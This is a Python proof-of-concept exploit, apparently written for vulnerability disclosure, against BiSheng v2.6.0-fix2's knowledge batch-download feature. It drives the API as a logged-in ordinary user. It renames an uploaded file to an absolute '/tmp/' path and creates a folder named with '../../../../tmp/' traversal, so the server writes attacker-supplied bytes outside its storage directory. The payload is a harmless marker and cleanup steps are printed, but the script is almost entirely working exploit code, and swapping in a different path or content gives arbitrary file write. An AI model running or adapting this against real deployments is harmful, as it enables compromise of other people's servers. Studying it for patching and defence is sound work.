#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge batch-download filename traversal allows arbitrary write (CWE-22, CVSS 8.8)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "").strip()
TAG = secrets.token_hex(4)
MARKER = "BISHENG_MARKER_" + TAG
DIR_MARKER = "BISHENG_MARKER_dir_" + TAG
PAYLOAD = ("%s benign marker written by the proof of concept\n" % MARKER).encode("utf-8")
PAYLOAD2 = ("%s benign marker written through the folder route\n" % DIR_MARKER).encode("utf-8")
BOUNDARY = "----bisheng" + secrets.token_hex(8)

def request(method, path, body=None, raw=None, headers=None):
    data = raw if raw is not None else (None if body is None else json.dumps(body).encode())
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if COOKIE:
        req.add_header("Cookie", "access_token_cookie=" + COOKIE)
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=120) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None
    return parsed.get("status_code"), parsed.get("data")

def show(label, status, raw, limit=260):
    code, data = envelope(raw)
    text = raw.decode("utf-8", "replace")
    print("[*] %s: HTTP %s status_code %s" % (label, status, code))
    print("    " + text[:limit].replace("\n", " "))

def upload(knowledge_id, filename, content):
    body = b""
    body += ("--" + BOUNDARY + "\r\n").encode()
    body += ('Content-Disposition: form-data; name="file"; filename="%s"\r\n' % filename).encode()
    body += b"Content-Type: text/plain\r\n\r\n"
    body += content + b"\r\n"
    body += ("--" + BOUNDARY + "--\r\n").encode()
    return request("POST", "/api/v1/knowledge/upload/%d" % knowledge_id, raw=body,
                   headers={"Content-Type": "multipart/form-data; boundary=" + BOUNDARY})

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; the vulnerable operations require a login.")
    sys.exit(2)

# Case 0: confirm the session is an ordinary, non-admin user
status, raw = request("GET", "/api/v1/user/info")
show("0a user info", status, raw)
status, raw = request("GET", "/api/v1/user/admin")
show("0b admin-only endpoint (expected refusal)", status, raw)

# Case A: rename the file to an absolute path, then batch download
status, raw = request("POST", "/api/v1/knowledge/space",
                      {"name": "poc_space_" + TAG, "description": "marker poc"})
show("A1 create space", status, raw)
code, data = envelope(raw)
if status != 200 or not data:
    print("[!] Could not create a knowledge space (check the workbench embedding model, code 10810).")
    sys.exit(3)
space_id = data["id"]

status, raw = upload(space_id, "payload.txt", PAYLOAD)
show("A2 upload", status, raw)
code, data = envelope(raw)
file_path = data["file_path"]

status, raw = request("POST", "/api/v1/knowledge/space/%d/files" % space_id,
                      {"file_path": [file_path]})
show("A3 attach file", status, raw)
code, data = envelope(raw)
file_id = data[0]["id"]

absolute_name = "/tmp/" + MARKER + ".txt"
status, raw = request("PUT", "/api/v1/knowledge/space/%d/files/%d" % (space_id, file_id),
                      {"name": absolute_name})
show("A4 rename to " + absolute_name, status, raw)

status, raw = request("POST", "/api/v1/knowledge/space/%d/files/batch-download" % space_id,
                      {"file_ids": [file_id]})
show("A5 batch download", status, raw)
code, data = envelope(raw)
print("    archive url: " + str((data or {}).get("url"))[:120])

# Case B: folder name traversal, then batch download of the folder
traversal_folder = "../../../../tmp/" + DIR_MARKER
status, raw = request("POST", "/api/v1/knowledge/space/%d/folders" % space_id,
                      {"name": traversal_folder})
show("B1 create folder " + traversal_folder, status, raw)
code, data = envelope(raw)
folder_id = data["id"]

status, raw = upload(space_id, "payload2.txt", PAYLOAD2)
show("B2 upload second file", status, raw)
code, data = envelope(raw)
file_path2 = data["file_path"]

status, raw = request("POST", "/api/v1/knowledge/space/%d/files" % space_id,
                      {"file_path": [file_path2], "parent_id": folder_id})
show("B3 attach file under traversal folder", status, raw)

status, raw = request("POST", "/api/v1/knowledge/space/%d/files/batch-download" % space_id,
                      {"folder_ids": [folder_id]})
show("B4 batch download folder", status, raw)
code, data = envelope(raw)
print("    archive url: " + str((data or {}).get("url"))[:120])

# Verification and cleanup are printed, not executed.
print("")
print("[*] Verify inside the backend container:")
print("    docker exec <backend-container> ls -l %s" % absolute_name)
print("    docker exec <backend-container> cat %s" % absolute_name)
print("    docker exec <backend-container> ls -l /tmp/%s/payload2.txt" % DIR_MARKER)
print("    (the written bytes equal the uploaded payload bytes)")
print("[*] Cleanup:")
print("    DELETE %s/api/v1/knowledge/space/%d  (with the same session)" % (BASE, space_id))
print("    docker exec <backend-container> rm -f %s" % absolute_name)
print("    docker exec <backend-container> rm -rf /tmp/%s" % DIR_MARKER)
